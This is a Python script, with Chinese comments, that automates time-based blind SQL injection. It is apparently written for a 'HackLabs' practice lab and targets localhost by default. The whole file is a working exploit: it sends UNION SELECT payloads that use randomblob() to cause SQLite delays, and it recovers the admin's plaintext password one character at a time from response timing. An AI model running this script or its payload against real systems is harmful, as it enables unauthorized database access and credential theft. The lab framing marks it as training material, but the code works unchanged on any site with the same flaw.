#!/usr/bin/env python3
"""
用于在 HackLabs（困难模式）中通过基于时间的盲 SQLi 自动化提取密码的脚本

用法：
  python3 sqli_timebased_extractor.py <目标地址>
  # 示例: python3 sqli_timebased_extractor.py <IP>

如果未指定目标地址，默认使用 http://localhost。
"""
import requests
import string
import time
import sys

USERNAME = "admin"
MAX_LEN = 32  # 要提取的密码最大长度
CHARS = string.ascii_letters + string.digits + string.punctuation

TIME_THRESHOLD = 2.5  # 判断条件为真的时间阈值（秒）

def extract_password(base_url):
    url = f"{base_url.rstrip('/')}/sqli/search"
    headers = {"User-Agent": "Mozilla/5.0"}
    password = ""
    print(f"[+] 正在提取用户 {USERNAME} 的 password_plain，目标地址：{url}")
    for pos in range(1, MAX_LEN+1):
        found = False
        for c in CHARS:
            payload = f"' UNION SELECT 0, (CASE WHEN (SELECT SUBSTR(password_plain,{pos},1) FROM users WHERE username='{USERNAME}')='{c}' THEN randomblob(300000000) ELSE 'x' END), 2, 3, 4 FROM products--"
            params = {"q": payload}
            start = time.time()
            try:
                r = requests.get(url, params=params, headers=headers, timeout=10)
            except Exception as e:
                print(f"[!] 连接错误: {e}")
                return password
            elapsed = time.time() - start
            if elapsed > TIME_THRESHOLD:
                password += c
                print(f"[+] 位置 {pos}: {c} （延迟 {elapsed:.2f}s）")
                found = True
                break
        if not found:
            print(f"[!] 密码结束，或未找到第 {pos} 位的字符")
            break
    print(f"[+] 提取的密码: {password}")
    return password

if __name__ == "__main__":
    if len(sys.argv) > 1:
        base_url = sys.argv[1]
    else:
        base_url = "http://localhost"
    extract_password(base_url)